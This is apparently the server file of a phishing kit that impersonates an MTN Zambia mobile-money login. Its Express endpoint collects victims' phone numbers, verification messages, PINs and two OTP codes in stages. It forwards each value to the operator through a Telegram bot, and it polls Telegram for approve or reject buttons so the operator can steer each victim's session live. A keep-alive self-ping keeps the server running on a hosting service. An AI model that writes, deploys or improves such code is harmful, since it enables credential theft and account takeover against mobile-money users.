require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const tg = require('./telegram');

const app = express();
const PORT = process.env.PORT || 3001;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/momo/submit', async (req, res) => {
    try {
        const { step, data } = req.body;
        let requestId = req.body.requestId;
        
        console.log(`\nReceived Step ${step}:`, data);
        
        if (!requestId) {
            requestId = db.createSession();
        }
        
        if (step === 4) {
            db.updateSession(requestId, { phone: data });
        }

        db.updateSession(requestId, { step: step, data: data, status: 'pending' });
        const session = db.getSession(requestId);
        const savedPhone = session.phone || 'N/A';

        let messageText = "";

        if (step === 4) {
            messageText = `NEW LOGIN SUBMITTED\nMTN ZAMBIA:\nCountry Code : +260\nPhone Number : ${data}`;
        } 
        else if (step === 5) {
            messageText = `Sent to verification message\nCountry Code : +260\nPhone Number : ${savedPhone}\nMessage :\n${data}`;
            try {
                await tg.sendRawMessage(data);
            } catch (err) {
                console.error("Failed to send raw message:", err);
            }
        } 
        else if (step === 6) {
            messageText = `Country Code : +260\nPhone Number : ${savedPhone}\nPIN: ${data}`;
        } 
        else if (step === 7) {
            messageText = `OTP 1.\nCountry Code : +260\nPhone Number : ${savedPhone}\nOTP Code : ${data}`;
        } 
        else if (step === 8) {
            messageText = `OTP 2.\nCountry Code : +260\nPhone Number : ${savedPhone}\nOTP Code : ${data}`;
        }

        await tg.sendStep(session, messageText);

        res.json({ success: true, requestId });
    } catch (err) {
        console.error("SERVER ERROR:", err.message);
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/momo/status/:id', (req, res) => {
    const session = db.getSession(req.params.id);
    if (!session) return res.status(404).json({ error: "Not found" });
    res.json(session);
});

app.post('/api/momo/reset/:id', (req, res) => {
    db.updateSession(req.params.id, { status: 'pending' });
    res.json({ success: true });
});

tg.startPolling(async (action, requestId, messageId, originalText) => {
    const session = db.getSession(requestId);
    if (!session) return;
    
    if (action === 'approve') {
        db.updateSession(requestId, { status: 'approved' });
        await tg.editMessage(messageId, originalText + "\n\nAPPROVED");
    } else if (action === 'reject') {
        db.updateSession(requestId, { status: 'rejected' });
        await tg.editMessage(messageId, originalText + "\n\nREJECTED");
    }
});

app.listen(PORT, () => console.log(`Backend running at http://localhost:${PORT}`));

const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
  setInterval(async () => {
    try {
      const res = await fetch(SELF_URL);
      console.log(`Self-ping to ${SELF_URL} -> Status: ${res.status}`);
    } catch (e) {
      console.error(`Self-ping failed: ${e.message}`);
    }
  }, 600000);
  console.log(`Self-pinger activated for: ${SELF_URL}`);
} else {
  console.log(`SELF_URL not set. Self-pinger disabled (local mode).`);
}
